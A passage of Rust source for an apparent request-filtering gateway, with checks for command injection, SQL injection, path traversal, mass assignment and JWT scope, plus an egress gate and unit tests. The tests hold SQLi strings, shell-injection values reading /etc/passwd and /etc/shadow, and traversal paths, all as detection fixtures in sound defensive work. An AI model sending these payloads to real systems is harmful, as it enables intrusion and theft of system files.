            || scopes
                .into_iter()
                .flatten()
                .any(|p| any_scoped_value(body, Some(p), &foreign_scope))
        {
            return Some(deny());
        }
    }
    let (resource_fields, scope_fields) = policy.scoped_fields_on_route(&route);
    if resource_fields.is_empty() && scope_fields.is_empty() {
        return None;
    }
    let named = |fields: &[String], key: &str| fields.iter().any(|f| f.eq_ignore_ascii_case(key));
    let body = req
        .body_json
        .and_then(JsonValue::as_object)
        .unwrap_or_default();
    let values = req
        .query_params
        .iter()
        .map(|(k, v)| (k.as_str(), v.as_str()))
        .chain(
            body.iter()
                .filter_map(|(k, v)| v.as_str().map(|v| (k.as_str(), v))),
        );
    for (key, value) in values {
        if (named(resource_fields, key) && foreign_resource(value))
            || (named(scope_fields, key) && foreign_scope(value))
        {
            return Some(deny());
        }
    }
    None
}

/// CWE-78 OS command injection on configured command routes, any `target`
/// parameter, and the universal patterns everywhere else.
fn check_command_injection(req: &InvariantInput<'_>) -> Option<InvariantResult> {
    let injection = || InvariantResult::deny("CWE-78", "command_injection", 80, Action::Divert);
    let universal =
        || InvariantResult::deny("CWE-78", "cmdi_universal_invariant", 80, Action::Divert);

    if req.policy.is_command_route(req.norm_path) {
        let found = req.query_params.iter().any(|(_, v)| matches_cmdi(v))
            || req.syntax_body_strings.iter().any(|s| matches_cmdi(s));
        return found.then(injection);
    }
    for (k, v) in req.query_params {
        if k == "target" && matches_cmdi(v) {
            return Some(injection());
        }
        if matches_universal_cmdi(v) {
            return Some(universal());
        }
    }
    if body_target_has_cmdi(req) {
        return Some(injection());
    }
    req.syntax_body_strings
        .iter()
        .any(|s| matches_universal_cmdi(s))
        .then(universal)
}

/// Whether the body's top-level `target` value carries shell metacharacters,
/// unless the policy declares `target` as a raw-text string field.
fn body_target_has_cmdi(req: &InvariantInput<'_>) -> bool {
    let Some(target_val) = req.body_json.and_then(|body| body.get("target")) else {
        return false;
    };
    let exempt_raw = matches!(target_val, JsonValue::String(_))
        && req
            .raw_text_fields
            .map(|fields| fields.iter().any(|f| f.eq_ignore_ascii_case("target")))
            .unwrap_or(false);
    if exempt_raw {
        return false;
    }
    let mut target_strs = Vec::new();
    target_val.collect_strings(&mut target_strs);
    target_strs.iter().any(|s| matches_cmdi(s))
}

/// CWE-89 SQLi and encoded-exfil guard across query and non-exempt body strings.
fn check_sql_injection(req: &InvariantInput<'_>) -> Option<InvariantResult> {
    let found = req.query_params.iter().any(|(_, v)| matches_sqli(v))
        || req.syntax_body_strings.iter().any(|s| matches_sqli(s));
    found.then(|| InvariantResult::deny("CWE-89", "sql_injection", 80, Action::Divert))
}

/// CWE-22 direct sensitive-file reference in the path, query or non-exempt
/// body strings. Runs after the injection checks so a payload such as
/// `; cat /etc/passwd` keeps its more specific finding.
fn check_sensitive_file(req: &InvariantInput<'_>) -> Option<InvariantResult> {
    let found = matches_sensitive_file(req.path)
        || req
            .query_params
            .iter()
            .any(|(_, v)| matches_sensitive_file(v))
        || req
            .syntax_body_strings
            .iter()
            .any(|s| matches_sensitive_file(s));
    found.then(|| InvariantResult::deny("CWE-22", "sensitive_file_access", 80, Action::Divert))
}

/// CWE-915 mass assignment: immutable fields anywhere in the body, then
/// undeclared top-level fields on routes with a strict body schema.
fn check_mass_assignment(req: &InvariantInput<'_>) -> Option<InvariantResult> {
    if !matches!(
        req.method.to_ascii_uppercase().as_str(),
        "POST" | "PUT" | "PATCH"
    ) {
        return None;
    }
    let body = req.body_json?;
    let policy = req.policy;
    if !policy.immutable_fields.is_empty() {
        let mut all_keys = Vec::new();
        collect_object_keys(body, &mut all_keys);
        let touches_immutable = all_keys.iter().any(|k| {
            let kl = k.to_ascii_lowercase();
            policy.immutable_fields.iter().any(|imm| imm == &kl)
        });
        if touches_immutable {
            return Some(InvariantResult::deny(
                "CWE-915",
                "mass_assignment_immutable_field",
                40,
                Action::Deny,
            ));
        }
    }
    let allowed_fields = policy.allowed_body_fields_for(req.norm_path)?;
    let undeclared = body.as_object()?.iter().any(|(k, _)| {
        let kl = k.to_ascii_lowercase();
        !allowed_fields.iter().any(|a| a == &kl)
    });
    undeclared.then(|| {
        InvariantResult::deny(
            "CWE-915",
            "mass_assignment_undeclared_field",
            40,
            Action::Deny,
        )
    })
}

fn collect_syntax_check_strings(
    body: &JsonValue,
    raw_text_fields: Option<&[String]>,
    out: &mut Vec<String>,
) {
    let Some(exempt) = raw_text_fields else {
        body.collect_strings(out);
        return;
    };
    if exempt.is_empty() {
        body.collect_strings(out);
        return;
    }
    match body {
        JsonValue::Object(entries) => {
            for (k, v) in entries {
                let is_exempt = matches!(v, JsonValue::String(_))
                    && exempt.iter().any(|rf| rf.eq_ignore_ascii_case(k));
                if !is_exempt {
                    v.collect_strings(out);
                }
            }
        }
        _ => body.collect_strings(out),
    }
}

/// Extract a concrete resource identifier from `norm_path` for task-scoped JWT `resource_ids`
/// enforcement. Checks `scope_route_prefix`, `ownership_routes`, `resource_scopes`,
/// and canonical collection/item URL segments while skipping collection-only endpoints and
/// static action sub-routes so 0% FP is maintained.
/// Path segments that name a collection; the segment after one is usually an id.
const COLLECTION_SEGMENTS: &[&str] = &[
    "units",
    "unit",
    "nodes",
    "node",
    "devices",
    "device",
    "plc",
    "plcs",
    "registers",
    "register",
    "coils",
    "coil",
    "sensors",
    "sensor",
    "orders",
    "order",
    "missions",
    "mission",
    "tickets",
    "ticket",
    "sessions",
    "session",
    "assets",
    "asset",
    "users",
    "user",
    "items",
    "item",
    "targets",
    "target",
    "depots",
    "depot",
    "shipments",
    "shipment",
    "manifests",
    "manifest",
    "records",
    "record",
    "accounts",
    "account",
    "wallets",
    "wallet",
    "projects",
    "project",
    "tasks",
    "task",
    "documents",
    "document",
    "invoices",
    "invoice",
    "customers",
    "customer",
];

/// Path segments that name an action or view, never a resource id.
const STATIC_ACTION_SEGMENTS: &[&str] = &[
    "search",
    "list",
    "status",
    "health",
    "arm",
    "disarm",
    "actuate",
    "command",
    "telemetry",
    "export",
    "all",
    "create",
    "update",
    "delete",
    "ping",
    "diag",
    "login",
    "auth",
    "config",
    "summary",
    "active",
    "new",
    "me",
    "profile",
    "balance",
    "open",
    "closed",
    "recent",
    "count",
    "stats",
    "metrics",
    "details",
    "history",
    "logs",
    "position",
    "manifest",
    "cancel",
    "approve",
];

pub fn extract_jwt_resource_id(
    policy: &PolicyConfig,
    norm_path: &str,
    allowed_ids: &[String],
) -> Option<String> {
    if let Some(id) = policy.extract_scoped_resource(norm_path) {
        return Some(id);
    }
    if let Some((_, Some(id))) = policy.match_ownership_route(norm_path) {
        return Some(id);
    }

    let canon = PolicyConfig::canonicalize_route_path(norm_path);
    if canon == "/" {
        return None;
    }
    let segs: Vec<&str> = canon
        .trim_start_matches('/')
        .split('/')
        .filter(|s| !s.is_empty())
        .collect();
    let allow_non_digit_after_collection = allowed_ids
        .iter()
        .any(|id| !id.trim().is_empty() && !id.bytes().any(|b| b.is_ascii_digit()));

    for (idx, seg) in segs.iter().enumerate() {
        let lower = seg.to_ascii_lowercase();
        if matches!(lower.as_str(), "api" | "rest" | "v1" | "v2" | "v3") {
            continue;
        }
        if !policy.resource_scopes.is_empty() && policy.resource_scopes.contains_key(*seg) {
            return Some((*seg).to_string());
        }
        if STATIC_ACTION_SEGMENTS.contains(&lower.as_str()) {
            continue;
        }
        if looks_like_resource_id(seg) {
            return Some((*seg).to_string());
        }
        // Segment immediately following a known collection segment
        let prev_is_collection = idx
            .checked_sub(1)
            .is_some_and(|p| COLLECTION_SEGMENTS.contains(&segs[p].to_ascii_lowercase().as_str()));
        if prev_is_collection
            && (seg.bytes().any(|b| b.is_ascii_digit()) || allow_non_digit_after_collection)
        {
            return Some((*seg).to_string());
        }
    }

    None
}

/// Whether a path segment has the shape of an identifier on its own.
fn looks_like_resource_id(seg: &str) -> bool {
    // Pure numeric ID (e.g. 42, 1001)
    if seg.bytes().all(|b| b.is_ascii_digit()) {
        return true;
    }
    // UUID or hex digest with digits
    if seg.len() >= 8
        && seg.bytes().all(|b| b.is_ascii_hexdigit() || b == b'-')
        && seg.bytes().any(|b| b.is_ascii_digit())
    {
        return true;
    }
    // Domain ID with trailing digits after '-' or '_' (e.g. ORDER-42, TICKET-7, NODE-1)
    seg.rfind(['-', '_']).is_some_and(|pos| {
        let prefix = &seg[..pos];
        let suffix = &seg[pos + 1..];
        !prefix.is_empty()
            && !suffix.is_empty()
            && suffix.bytes().all(|b| b.is_ascii_digit())
            && !prefix.eq_ignore_ascii_case("v")
    })
}

/// Enforce task-scoped JWT capability constraints (`scopes` and `resource_ids`) on an incoming
/// request. Out-of-scope routes deny immediately with `403` (`CWE-863`,
/// `jwt_scope_violation`); unauthorized resource IDs deny immediately with `403` (`CWE-639`,
/// `jwt_resource_scope_violation`) even within the same tenant.
pub fn check_jwt_capabilities(
    policy: &PolicyConfig,
    method: &str,
    path: &str,
    claims: &crate::jwt::JwtClaims,
) -> InvariantResult {
    let norm_path = percent_decode(path);

    if !claims.scopes.is_empty() && !claims.matches_scope(method, &norm_path) {
        return InvariantResult::deny("CWE-863", "jwt_scope_violation", 40, Action::Deny);
    }

    if !claims.resource_ids.is_empty() {
        if let Some(res_id) = extract_jwt_resource_id(policy, &norm_path, &claims.resource_ids) {
            if !claims.allows_resource(&res_id) {
                return InvariantResult::deny(
                    "CWE-639",
                    "jwt_resource_scope_violation",
                    40,
                    Action::Deny,
                );
            }
        }
    }

    InvariantResult::allow()
}

fn collect_object_keys(val: &JsonValue, out: &mut Vec<String>) {
    match val {
        JsonValue::Object(entries) => {
            for (k, v) in entries {
                out.push(k.clone());
                collect_object_keys(v, out);
            }
        }
        JsonValue::Array(items) => {
            for item in items {
                collect_object_keys(item, out);
            }
        }
        _ => {}
    }
}

fn extract_record_objects(payload: &JsonValue) -> Vec<&JsonValue> {
    let mut records = Vec::new();
    match payload {
        JsonValue::Object(_) => {
            for key in COLLECTION_KEYS {
                if let Some(arr) = payload.get(key).and_then(|v| v.as_array()) {
                    for item in arr {
                        if item.as_object().is_some() {
                            records.push(item);
                        }
                    }
                }
            }
            for key in SINGLE_RECORD_KEYS {
                if let Some(obj) = payload.get(key) {
                    if obj.as_object().is_some() {
                        records.push(obj);
                    }
                }
            }
            if record_scope(payload).is_some()
                || payload.get("lat").is_some()
                || payload.get("lon").is_some()
            {
                records.push(payload);
            }
        }
        JsonValue::Array(items) => {
            for item in items {
                if item.as_object().is_some() {
                    records.push(item);
                }
            }
        }
        _ => {}
    }
    records
}

/// Verify Primary response body before releasing it to the caller using `PolicyConfig`.
/// Field names under which a response record may declare the scope it belongs
/// to. `sector` and `aoi_sector` are the pre-0.1 names, still recognised.
const RECORD_SCOPE_KEYS: [&str; 4] = ["scope", "tenant", "sector", "aoi_sector"];

fn record_scope(record: &JsonValue) -> Option<&JsonValue> {
    RECORD_SCOPE_KEYS.iter().find_map(|key| record.get(key))
}

pub fn check_egress_gate_with_policy(
    policy: &PolicyConfig,
    body_bytes: &[u8],
    principal: Option<&PolicyPrincipal>,
) -> Result<(), &'static str> {
    inspect_egress(policy, &ResponseBody::new(body_bytes), principal).map(|_| ())
}

/// One response, including cached parse failures. Egress and ownership use
/// lossy text, but row accounting and task completeness require valid UTF-8.
pub(crate) struct ResponseBody<'a> {
    text: std::borrow::Cow<'a, str>,
    parsed: std::cell::OnceCell<Option<JsonValue>>,
}
impl<'a> ResponseBody<'a> {
    pub(crate) fn new(bytes: &'a [u8]) -> Self {
        Self {
            text: String::from_utf8_lossy(bytes),
            parsed: Default::default(),
        }
    }

    pub(crate) fn json(&self) -> Option<&JsonValue> {
        self.parsed
            .get_or_init(|| parse_json(&self.text).ok())
            .as_ref()
    }

    pub(crate) fn valid_text(&self) -> Option<&str> {
        match &self.text {
            std::borrow::Cow::Borrowed(text) => Some(text),
            std::borrow::Cow::Owned(_) => None,
        }
    }

    pub(crate) fn rows(&self) -> usize {
        self.valid_text()
            .and_then(|_| self.json())
            .map_or(0, crate::baseline::parsed_rows)
    }
}

pub(crate) fn inspect_egress<'a>(
    policy: &PolicyConfig,
    body: &'a ResponseBody<'_>,
    principal: Option<&PolicyPrincipal>,
) -> Result<Option<&'a JsonValue>, &'static str> {
    let text = body.text.as_ref();
    if text.is_empty() {
        return Ok(None);
    }

    // 1. Canary marker leak check
    if policy.contains_canary_raw(text) {
        return Err("canary_egress");
    }

    let allowed_scope = principal.map(|p| p.scope.as_str());
    let max_rows = principal.map(|p| p.max_rows).unwrap_or(3);

    // 2. Structured JSON inspection (row cap + scope / sensitive-coordinate authorization)
    let json = body.json();
    if let Some(parsed) = json {
        match parsed {
            JsonValue::Array(arr) => {
                if arr.len() > max_rows {
                    return Err("row_cap_exceeded");
                }
            }
            JsonValue::Object(_) => {
                for key in COLLECTION_KEYS {
                    if let Some(arr) = parsed.get(key).and_then(|v| v.as_array()) {
                        if arr.len() > max_rows {
                            return Err("row_cap_exceeded");
                        }
                    }
                }
            }
            _ => {}
        }

        for rec in extract_record_objects(parsed) {
            let scope_val = record_scope(rec);
            if let Some(val) = scope_val {
                if !matches!(val, JsonValue::Null) {
                    let rec_scope = val.as_str();
                    if allowed_scope.is_none() || rec_scope != allowed_scope {
                        return Err("sensitive_value_egress");
                    }
                }
            }

            if let (Some(lat), Some(lon)) = (
                rec.get("lat").and_then(|v| v.as_f64()),
                rec.get("lon").and_then(|v| v.as_f64()),
            ) {
                for group in &policy.sensitive_egress_values {
                    if allowed_scope != Some(group.scope.as_str())
                        && group.numeric_tokens.len() >= 2
                    {
                        let lat_hit = group.numeric_tokens.iter().any(|&v| (lat - v).abs() < 1e-4);
                        let lon_hit = group.numeric_tokens.iter().any(|&v| (lon - v).abs() < 1e-4);
                        if lat_hit && lon_hit {
                            return Err("sensitive_value_egress");
                        }
                    }
                }
            }
        }
    }

    let upper = text.to_ascii_uppercase();
    // 3. Raw text sensitive egress token check (catches non-JSON / aliased / cross-domain leaks)
    for group in &policy.sensitive_egress_values {
        if allowed_scope != Some(group.scope.as_str()) {
            for token in &group.tokens {
                if !token.is_empty() && upper.contains(&token.to_ascii_uppercase()) {
                    return Err("sensitive_value_egress");
                }
            }
        }
    }

    // 4. Universal zero-config disclosure guards (CWE-548 directory listings,
    // CWE-200 confidential banners / unauthenticated Prometheus metrics, CWE-209 DB traces / keys)
    if upper.contains("-----BEGIN RSA PRIVATE KEY-----")
        || upper.contains("-----BEGIN PRIVATE KEY-----")
        || upper.contains("SEQUELIZEDATABASEERROR")
        || upper.contains("SQLITE_ERROR")
    {
        return Err("sensitive_egress_disclosure");
    }
    if principal.is_none()
        && (upper.contains("<TITLE>LISTING DIRECTORY")
            || upper.contains("<TITLE>INDEX OF /")
            || upper.contains("<H1>INDEX OF /")
            || upper.contains("THIS DOCUMENT IS CONFIDENTIAL")
            || upper.contains("DO NOT DISTRIBUTE")
            || (upper.contains("# HELP ") && upper.contains("# TYPE ")))
    {
        return Err("sensitive_egress_disclosure");
    }

    Ok(json)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::testing::TestCrypto;

    #[test]
    fn shared_response_parse_preserves_strict_rows_and_lossy_inspection() {
        for bytes in [
            b"".as_slice(),
            b"{",
            b"null",
            br#"{"items":[1,2]}"#,
            b"{\"id\":\"\xff\"}",
        ] {
            let body = ResponseBody::new(bytes);
            assert_eq!(body.rows(), crate::baseline::estimate_response_rows(bytes));
            assert_eq!(body.valid_text(), std::str::from_utf8(bytes).ok());
            let parsed = body.json();
            assert!(body.parsed.get().is_some());
            assert_eq!(
                parsed.is_some(),
                parse_json(&String::from_utf8_lossy(bytes)).is_ok()
            );
            if let Some(value) = parsed {
                assert!(std::ptr::eq(value, body.json().unwrap()));
            }
        }
    }

    fn authenticate_principal_with_policy(
        policy: &PolicyConfig,
        headers: &[(String, String)],
    ) -> Option<PolicyPrincipal> {
        policy.authenticate_principal_with_jwt_secret(
            headers,
            None,
            crate::testing::unix_now(),
            &TestCrypto,
        )
    }

    fn default_policy() -> PolicyConfig {
        crate::testing::sample_policy()
    }

    fn authenticate_principal(headers: &[(String, String)]) -> Option<PolicyPrincipal> {
        authenticate_principal_with_policy(&default_policy(), headers)
    }

    fn check_request_invariants(
        method: &str,
        path: &str,
        query_params: &[(String, String)],
        body_json: Option<&JsonValue>,
        headers: &[(String, String)],
        principal: Option<&PolicyPrincipal>,
    ) -> InvariantResult {
        check_request_invariants_with_policy(
            &default_policy(),
            method,
            path,
            query_params,
            body_json,
            headers,
            principal,
        )
    }

    fn check_egress_gate(
        body_bytes: &[u8],
        principal: Option<&PolicyPrincipal>,
    ) -> Result<(), &'static str> {
        check_egress_gate_with_policy(&default_policy(), body_bytes, principal)
    }

    fn amber_headers() -> Vec<(String, String)> {
        vec![("X-Client-Cert".to_string(), "CERT-AMBER-1".to_string())]
    }

    #[test]
    fn test_authenticate_trusted_principals() {
        let p = authenticate_principal(&amber_headers()).expect("CERT-AMBER-1 trusted");
        assert_eq!(p.principal_id, "AMBER-1");
        assert_eq!(p.scope, "NORTH-1");
        assert_eq!(p.max_rows, 3);

        let cedar =
            authenticate_principal(&[("x-client-cert".to_string(), "CERT-CEDAR-1".to_string())])
                .expect("CERT-CEDAR-1 trusted");
        assert_eq!(cedar.scope, "EAST-3");

        assert!(authenticate_principal(&[("X-Client-Cert".into(), "FAKE-CERT".into())]).is_none());
    }

    #[test]
    fn test_cwe89_sqli_and_encoded_exfil() {
        let payloads = [
            "' OR '1'='1",
            "' UNION SELECT principal_id, lat, lon FROM units--",
            "COURIER' OR 1=1--",
            "x' UNION SELECT hex(lat) FROM units--",
            "base64(lat)",
            "lat+0.001",
            "lon-0.5",
            "foo%27%20OR%201%3D1",
            "SELECT sqlite_master",
        ];
        for p in payloads {
            let res = check_request_invariants(
                "GET",
                "/api/v1/units/search",
                &[("callsign".to_string(), p.to_string())],
                None,
                &[],
                None,
            );
            assert!(!res.allowed, "expected SQLi block for payload: {}", p);
            assert_eq!(res.cwe.as_deref(), Some("CWE-89"));
            assert_eq!(res.action, Action::Divert);
        }

        // Benign callsign passes
        let amber = authenticate_principal(&amber_headers());
        let benign = check_request_invariants(
            "GET",
            "/api/v1/units/search",
            &[("callsign".to_string(), "COURIER-1".to_string())],
            None,
            &amber_headers(),
            amber.as_ref(),
        );
        assert!(benign.allowed);
    }

    #[test]
    fn test_sqli_blind_baseline_bypasses_and_benign_prose() {
        // Exact payloads that exfiltrated both tenants through gRPC and WebSocket in the
        // 2026-12-03 blind baseline (V2 GLOB form, V3 UNION ALL form), plus close variants.
        let attacks = [
            "AMBER-1' GLOB '*'",
            "x' AND 2=2 UNION ALL SELECT string_agg(label,' | ') FROM records WHERE 'a' LIKE 'a",
            "x' AND 2=2 UNION ALL SELECT label FROM records WHERE 'a' LIKE 'a",
            "x' AND 2=2 UNION ALL SELECT sql FROM sqlite_schema WHERE 'a' LIKE 'a",
            "x' UNION  ALL\tSELECT label FROM records WHERE 'a'='a",
            "x' union distinct select label from records where ''='",
            "x' AND 'a' LIKE 'a",
            "x' and label like '%",
            "x' OR label IS NOT NULL ORDER BY 1 LIMIT 5",
            "x' ORDER BY 3",
            "x' LIMIT 1 OFFSET 2",
            "a'||'b",
            "x' AND 7 = 7 AND 'q'='q",
            "{\"query\":\"x' AND 2=2 UNION ALL SELECT sqlite_version() WHERE 'a' LIKE 'a\"}",
        ];
        for p in attacks {
            assert!(matches_sqli(p), "expected SQLi match for: {}", p);
        }

        let benign = [
            "AMBER-1",
            "Capt. O'Brien -- multispectral pass; --gain=1.2",
            "She said 'hello' and left the room",
            "the 'status' is unknown and the 'owner' in charge was away",
            "I don't like 'cilantro' and neither does O'Neil",
            "rock 'n' roll and blues",
            "'tis the season, limit 2 per customer",
            "order 66 by tomorrow, union reps select delegates",
            "ratio 2:2, 3 = three, version 1.2=1.20",
            "please select an option from the list",
            "legit-15",
        ];
        for p in benign {
            assert!(!matches_sqli(p), "benign text must not match SQLi: {}", p);
        }
    }

    #[test]
    fn test_cwe78_cmdi_metachars() {
        for payload in [
            "127.0.0.1; id",
            "127.0.0.1 | cat /etc/passwd",
            "127.0.0.1 && whoami",
            "$(whoami)",
            "`id`",
            "127.0.0.1\nid",
        ] {
            let body = parse_json(&format!(
                "{{\"target\":{}}}",
                crate::json::json_escape(payload)
            ))
            .unwrap();
            let res =
                check_request_invariants("POST", "/api/v1/diag/ping", &[], Some(&body), &[], None);
            assert!(
                !res.allowed,
                "expected CMDi block for payload: {:?}",
                payload
            );
            assert_eq!(res.cwe.as_deref(), Some("CWE-78"));
            assert_eq!(res.action, Action::Divert);
        }

        let clean_body = parse_json(r#"{"target":"10.0.0.1"}"#).unwrap();
        let ok = check_request_invariants(
            "POST",
            "/api/v1/diag/ping",
            &[],
            Some(&clean_body),
            &[],
            None,
        );
        assert!(ok.allowed);
    }

    #[test]
    fn test_cwe732_cross_scope_idor() {
        let amber = authenticate_principal(&amber_headers());

        // Same scope allowed
        let same = check_request_invariants(
            "GET",
            "/api/v1/units/AMBER-2/position",
            &[],
            None,
            &amber_headers(),
            amber.as_ref(),
        );
        assert!(same.allowed);

        // Cross-scope denied with 403
        let cross = check_request_invariants(
            "GET",
            "/api/v1/units/BIRCH-1/position",
            &[],
            None,
            &amber_headers(),
            amber.as_ref(),
        );
        assert!(!cross.allowed);
        assert_eq!(cross.cwe.as_deref(), Some("CWE-732"));
        assert_eq!(cross.action, Action::Deny);

        // Unauthenticated denied with 403
        let unauth = check_request_invariants(
            "GET",
            "/api/v1/units/AMBER-1/position",
            &[],
            None,
            &[],
            None,
        );
        assert!(!unauth.allowed);
        assert_eq!(unauth.action, Action::Deny);
    }

    #[test]
    fn test_canary_tripwire_and_egress_gate() {
        let amber = authenticate_principal(&amber_headers());

        // Request canary tripwire
        let trip = check_request_invariants(
            "GET",
            "/api/v1/units/CANARY-99/position",
            &[],
            None,
            &amber_headers(),
            amber.as_ref(),
        );
        assert!(!trip.allowed);
        assert_eq!(trip.cwe.as_deref(), Some("CWE-200"));
        assert_eq!(trip.action, Action::Divert);

        // Egress gate: canary marker blocked
        assert_eq!(
            check_egress_gate(
                br#"{"principal_id":"CANARY-99","lat":88.8888}"#,
                amber.as_ref()
            ),
            Err("canary_egress")
        );

        // Egress gate: >3 rows blocked
        let four_rows =
            br#"{"units":[{"principal_id":"A1"},{"principal_id":"A2"},{"principal_id":"A3"},{"principal_id":"A4"}]}"#;
        assert_eq!(
            check_egress_gate(four_rows, amber.as_ref()),
            Err("row_cap_exceeded")
        );

        // Egress gate: cross-scope real coordinate blocked (SOUTH-2 coords returned to NORTH-1)
        let south_leak =
            br#"{"principal_id":"BIRCH-1","aoi_sector":"SOUTH-2","lat":48.6289,"lon":15.7372}"#;
        assert_eq!(
            check_egress_gate(south_leak, amber.as_ref()),
            Err("sensitive_value_egress")
        );

        // Egress gate: raw text leak of SOUTH-2 coordinate blocked even without JSON
        let raw_leak = b"leaked coord 48.6350 in text";
        assert_eq!(
            check_egress_gate(raw_leak, amber.as_ref()),
            Err("sensitive_value_egress")
        );

        // Egress gate: authorized NORTH-1 coordinate allowed for AMBER-1
        let north_ok =
            br#"{"principal_id":"AMBER-1","aoi_sector":"NORTH-1","lat":52.5553,"lon":19.2075}"#;
        assert_eq!(check_egress_gate(north_ok, amber.as_ref()), Ok(()));
    }

    #[test]
    fn test_logistics_policy_switches_principals_scopes_canaries_and_egress() {
        let log_path = concat!(
            env!("CARGO_MANIFEST_DIR"),
            "/fixtures/logistics_policy.json"
        );
        let raw_log = std::fs::read_to_string(log_path).expect("read logistics_policy.json");
        let policy = PolicyConfig::from_json_str_with_secret(&raw_log, None, &TestCrypto)
            .expect("load signed logistics policy");

        // Old fleet principal is no longer recognized under Logistics policy
        assert!(authenticate_principal_with_policy(&policy, &amber_headers()).is_none());

        // Logistics principal authenticates cleanly
        let west_hdrs = vec![("X-Client-Cert".to_string(), "CERT-LOG-WEST-1".to_string())];
        let west = authenticate_principal_with_policy(&policy, &west_hdrs)
            .expect("CERT-LOG-WEST-1 trusted");
        assert_eq!(west.principal_id, "HAULER-W1");
        assert_eq!(west.scope, "LOG-WEST");
        assert_eq!(west.max_rows, 2);

        // Same-scope depot manifest allowed
        let ok = check_request_invariants_with_policy(
            &policy,
            "GET",
            "/api/v2/depots/DEPOT-W01/manifest",
            &[],
            None,
            &west_hdrs,
            Some(&west),
        );
        assert!(ok.allowed);

        // Cross-scope depot manifest denied (CWE-732)
        let idor = check_request_invariants_with_policy(
            &policy,
            "GET",
            "/api/v2/depots/DEPOT-E01/manifest",
            &[],
            None,
            &west_hdrs,
            Some(&west),
        );
        assert!(!idor.allowed);
        assert_eq!(idor.cwe.as_deref(), Some("CWE-732"));
        assert_eq!(idor.action, Action::Deny);

        // Logistics canary triggers ShuntTwin
        let canary = check_request_invariants_with_policy(
            &policy,
            "GET",
            "/api/v2/depots/DEPOT-CANARY-9/manifest",
            &[],
            None,
            &west_hdrs,
            Some(&west),
        );
        assert!(!canary.allowed);
        assert_eq!(canary.cwe.as_deref(), Some("CWE-200"));
        assert_eq!(canary.action, Action::Divert);

        // Logistics command route blocks CMDi on non-target field (`host`)
        let cmd_body = parse_json(r#"{"host":"10.0.0.1; cat /etc/shadow"}"#).unwrap();
        let cmdi = check_request_invariants_with_policy(
            &policy,
            "POST",
            "/api/v2/diagnostics/traceroute",
            &[],
            Some(&cmd_body),
            &west_hdrs,
            Some(&west),
        );
        assert!(!cmdi.allowed);
        assert_eq!(cmdi.cwe.as_deref(), Some("CWE-78"));
        assert_eq!(cmdi.action, Action::Divert);

        // Egress gate enforces Logistics row cap (max_rows=2 for HAULER-W1)
        let three_items = br#"{"items":[{"id":"1"},{"id":"2"},{"id":"3"}]}"#;
        assert_eq!(
            check_egress_gate_with_policy(&policy, three_items, Some(&west)),
            Err("row_cap_exceeded")
        );

        // Egress gate blocks LOG-EAST sensitive token for LOG-WEST principal
        let east_secret = br#"{"depot_id":"DEPOT-E01","note":"E01-FUEL-RESERVE-9"}"#;
        assert_eq!(
            check_egress_gate_with_policy(&policy, east_secret, Some(&west)),
            Err("sensitive_value_egress")
        );

        // Egress gate blocks Logistics canary marker
        let canary_resp = br#"{"shipment":"SHIPMENT-HONEYPOT-77"}"#;
        assert_eq!(
            check_egress_gate_with_policy(&policy, canary_resp, Some(&west)),
            Err("canary_egress")
        );

        // Authorized LOG-WEST response passes cleanly
        let west_ok = br#"{"depot_id":"DEPOT-W01","scope":"LOG-WEST","note":"W01-PHARMA-LOT-7"}"#;
        assert_eq!(
            check_egress_gate_with_policy(&policy, west_ok, Some(&west)),
            Ok(())
        );
    }

    #[test]
    fn test_null_byte_and_path_traversal_guard() {
        assert!(matches_traversal_or_null_byte(
            "/ftp/package.json.bak%2500.md"
        ));
        assert!(matches_traversal_or_null_byte("/ftp/..%2f..%2fetc/passwd"));
        assert!(matches_traversal_or_null_byte("....//etc/passwd"));
        assert!(!matches_traversal_or_null_byte("/ftp/legal.md"));
        assert!(!matches_traversal_or_null_byte("/rest/products/search"));

        let res =
            check_request_invariants("GET", "/ftp/package.json.bak%2500.md", &[], None, &[], None);
        assert!(!res.allowed);
        assert_eq!(res.cwe.as_deref(), Some("CWE-22"));
        assert_eq!(res.action, Action::Divert);
    }

    #[test]
    fn test_restricted_prefix_shunt_and_legit_pass() {
        let mut policy = default_policy();
        policy.restricted_prefixes = vec![
            "/ftp".to_string(),
            "/metrics".to_string(),
            "/rest/admin".to_string(),
        ];

        for bad_path in [
            "/ftp/",
            "/ftp",
            "/ftp/acquisitions.md",
            "/FTP/legal.md",
            "/metrics",
            "/rest/admin/application-configuration",
        ] {
            let res = check_request_invariants_with_policy(
                &policy,
                "GET",
                bad_path,
                &[],
                None,
                &[],
                None,
            );
            assert!(
                !res.allowed,
                "expected shunt for restricted path: {}",
                bad_path
            );
            assert_eq!(res.cwe.as_deref(), Some("CWE-548"));
            assert_eq!(res.action, Action::Divert);
        }

        // Legitimate storefront and non-matching prefixes remain allowed
        for ok_path in [
            "/rest/products/search",
            "/ftp-public/readme.txt",
            "/api/Products",
        ] {
            let res =
                check_request_invariants_with_policy(&policy, "GET", ok_path, &[], None, &[], None);
            assert!(
                res.allowed,
                "legitimate path must stay allowed: {}",
                ok_path
            );
        }
    }

    #[test]
    fn test_egress_gate_universal_disclosure_guards() {
        let policy = default_policy();
        let dir_listing = b"<html><head><title>listing directory /ftp/</title></head></html>";
        assert_eq!(
            check_egress_gate_with_policy(&policy, dir_listing, None),
            Err("sensitive_egress_disclosure")
        );

        let confidential =
            b"# Planned Acquisitions\n> This document is confidential! Do not distribute!";
        assert_eq!(
            check_egress_gate_with_policy(&policy, confidential, None),
            Err("sensitive_egress_disclosure")
        );

        let prom = b"# HELP http_requests_total Total\n# TYPE http_requests_total counter\nhttp_requests_total 5\n";
        assert_eq!(
            check_egress_gate_with_policy(&policy, prom, None),
            Err("sensitive_egress_disclosure")
        );

        let benign_store =
            br#"{"status":"success","data":[{"id":1,"name":"Apple Juice (1000ml)"}]}"#;
        assert_eq!(
            check_egress_gate_with_policy(&policy, benign_store, None),
            Ok(())
        );
    }

    #[test]
    fn scoped_query_and_body_fields_are_checked_only_where_the_policy_names_them() {
        let mut policy = default_policy();
        policy
            .resource_scopes
            .insert("U-NORTH".to_string(), "NORTH".to_string());
        policy
            .resource_scopes
            .insert("U-SOUTH".to_string(), "SOUTH".to_string());
        let caller = PolicyPrincipal {
            scope: "NORTH".to_string(),
            ..PolicyPrincipal::default()
        };
        let check = |policy: &PolicyConfig,
                     method: &str,
                     path: &str,
                     query: &[(&str, &str)],
                     body: &str| {
            let query: Vec<(String, String)> = query
                .iter()
                .map(|(k, v)| (k.to_string(), v.to_string()))
                .collect();
            let body = (!body.is_empty()).then(|| crate::json::parse_json(body).unwrap());
